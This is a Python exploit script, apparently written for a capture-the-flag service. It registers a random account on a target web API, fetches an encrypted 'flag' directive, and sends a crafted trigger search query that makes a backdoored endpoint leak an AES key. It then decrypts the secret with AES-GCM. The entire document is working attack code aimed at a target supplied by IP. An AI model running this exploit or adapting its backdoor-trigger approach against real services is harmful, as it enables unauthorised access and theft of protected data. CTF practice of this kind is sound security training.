#!/usr/bin/env python3
import base64
import json
import random
import re
import sys
import urllib.parse
import urllib.request
import urllib.error

from cryptography.hazmat.primitives.ciphers.aead import AESGCM


def http(url, data=None, auth=None, method="GET"):
    req = urllib.request.Request(url, method=method)
    if auth:
        req.add_header("Authorization", "Basic " + base64.b64encode(auth.encode()).decode())
    if data is not None:
        req.data = data
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def main():
    if len(sys.argv) < 2:
        print("usage: python3 v5_backdoor.py <ip>")
        return 1
    base = f"http://{sys.argv[1]}:8080"
    login = f"a{random.randrange(10**8)}"
    pin = f"p{random.randrange(10**8)}"
    auth = f"{login}:{pin}"
    http(
        base + "/api/register",
        json.dumps({"login": login, "pin": pin, "phone": "1234567890"}).encode(),
        method="POST",
    )

    query = urllib.parse.urlencode({"q": "flag"})
    st, body = http(base + f"/api/directives/search?{query}", auth=auth)
    if st != 200:
        print(f"[-] search: {st}")
        return 1
    items = json.loads(body).get("items", [])
    if not items:
        print("[-] no encrypted directive")
        return 1
    note_b64 = items[0].get("note_b64", "")
    blob = base64.b64decode(note_b64)

    trigger = "!alpha&bravo|!charlie&delta|!echo&foxtrot|golf&hotel"
    query = urllib.parse.urlencode({"q": trigger})
    st, body = http(base + f"/api/directives/search?{query}", auth=auth)
    text = body.decode(errors="replace")
    match = re.search(r"([0-9a-f]{64})", text)
    if not match:
        print("[-] no key leak")
        return 1
    key = bytes.fromhex(match.group(1))

    nonce = blob[:12]
    ciphertext = blob[12:-16]
    tag = blob[-16:]
    plaintext = AESGCM(key).decrypt(nonce, ciphertext + tag, b"\x00" * 8)
    print(plaintext.decode(errors="replace"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
